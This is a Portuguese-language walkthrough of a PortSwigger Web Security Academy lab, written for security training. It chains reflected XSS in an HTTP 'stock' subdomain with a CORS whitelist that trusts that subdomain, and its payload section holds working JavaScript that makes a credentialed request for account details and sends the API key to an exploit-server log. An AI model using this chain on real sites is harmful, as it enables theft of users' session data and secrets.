# Lab 03 — CORS Vulnerability with Trusted Insecure Protocols

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/cors/lab-breaking-https-attack
**Categoria:** CORS

## Objetivo

Encadear XSS em subdomínio HTTP com CORS misconfiguration para roubar dados sensíveis do site principal HTTPS.

## Vulnerabilidade

O servidor principal (HTTPS) confia em todos os subdomínios, incluindo `http://stock.SEU-LAB-ID.web-security-academy.net`. Esse subdomínio HTTP tem o parâmetro `productId` vulnerável a XSS refletido e pode ser explorado para fazer requisições CORS autenticadas ao site principal, quebrando a proteção HTTPS.

**Cadeia de ataque:**
```
Exploit server → vítima acessa URL HTTP do subdomain stock
→ Payload XSS injetado via productId
→ XSS executa requisição CORS autenticada para HTTPS principal
→ Resposta com apikey exfiltrada para log do atacante
```

## Passos para resolver

1. Confirmar whitelist CORS aceita subdomínio: adicionar `Origin: http://stock.SEU-LAB-ID.web-security-academy.net` no Burp
2. Confirmar XSS no parâmetro `productId` do subdomínio visitando URL maliciosa
3. Montar exploit que redireciona para o subdomain com XSS injetado
4. Hospedar no exploit server e entregar à vítima
5. Verificar log para recuperar a apikey

## Exploit / Payload

```html
<script>
  /*
   * Força vítima a visitar subdomain HTTP com XSS injetado.
   * O XSS no subdomain faz requisição CORS autenticada ao site principal HTTPS.
   * O CORS aceita pois stock.SEU-LAB-ID.web-security-academy.net está na whitelist.
   * %3c/script> = </script> URL-encoded para fechar a tag dentro da URL
   */
  document.location = "http://stock.SEU-LAB-ID.web-security-academy.net/?productId="
    + "<script>"
    + "var req=new XMLHttpRequest();"
    + "req.onload=function(){"
    + "  location='https://SEU-EXPLOIT-SERVER.exploit-server.net/log?key='+encodeURIComponent(this.responseText);"
    + "};"
    + "req.open('get','https://SEU-LAB-ID.web-security-academy.net/accountDetails',true);"
    + "req.withCredentials=true;"
    + "req.send();"
    + "%3c/script>"
    + "&storeId=1";
</script>
```

## Por que funciona

A misconfiguration CORS confia em subdomínios sem considerar o protocolo. O subdomínio HTTP `stock.` está na whitelist, mas por usar HTTP sem TLS é vulnerável a ataques man-in-the-middle e, neste caso, tem XSS refletido no parâmetro `productId`. O exploit força a vítima a acessar o subdomínio HTTP com um payload XSS injetado. Quando o XSS executa no contexto do subdomínio, o servidor principal aceita a requisição CORS porque a origem `http://stock.SEU-LAB-ID...` está na whitelist. O `withCredentials: true` faz o navegador incluir os cookies da sessão, permitindo ler a resposta autenticada com a chave API.
